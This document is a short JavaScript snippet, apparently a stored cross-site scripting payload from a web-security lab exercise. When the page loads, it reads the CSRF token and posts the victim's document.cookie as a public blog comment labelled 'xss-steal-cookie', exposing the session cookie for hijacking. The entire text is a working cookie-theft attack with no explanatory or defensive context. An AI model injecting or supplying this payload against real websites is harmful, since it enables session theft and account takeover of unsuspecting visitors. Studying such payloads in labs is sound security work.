<script>
	// set point to wait until DOM content load
	window.addEventListener('DOMContentLoaded', function(){
		
		// set csrf token form html
		var token = document.getElementsByName('csrf')[0].value;
		var data = new FormData();

		// parameters can be change request
		data.append('csrf', token);
		data.append('postId', 5);
		data.append('comment', document.cookie);
		data.append('name', 'xss-steal-cookie');
		data.append('email', 'victim@mail.com');
		data.append('website', 'http://example.com');

		fetch('/post/comment', {
			method: 'POST',
			mode: 'no-cors',
			body: data
		});
	});

</script>
